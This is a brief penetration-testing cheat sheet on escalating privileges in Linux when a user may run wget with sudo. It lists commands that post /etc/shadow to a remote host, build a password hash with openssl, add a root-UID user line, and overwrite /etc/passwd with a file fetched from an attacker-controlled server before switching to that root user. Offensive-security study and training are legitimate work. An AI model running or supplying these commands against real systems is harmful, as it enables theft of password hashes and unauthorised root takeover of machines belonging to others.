# WGET + Priv Esc Linux

- Situations where you have sudo privileges to run WGET
- Can use WGET to exfiltrate sensitive files 
- Download exploits/scripts etc 

```
sudo wget --post-file=/etc/shadow remoteIP:remotePort
```

```
wget https://filetodownload
```

- You could also overwrite /etc/passwd or shadow to include your own user

```
openssl passwd -1 -salt username password
```

- Copy the /etc/passwd file and add malicious user in with root UID

```
user:passwdhash:0:0:root:/root:/bin/bash
```

- Host new file and then use wget to download it 

```
wget -O /etc/passwd http://malicous/passwd
```

- su to new root user 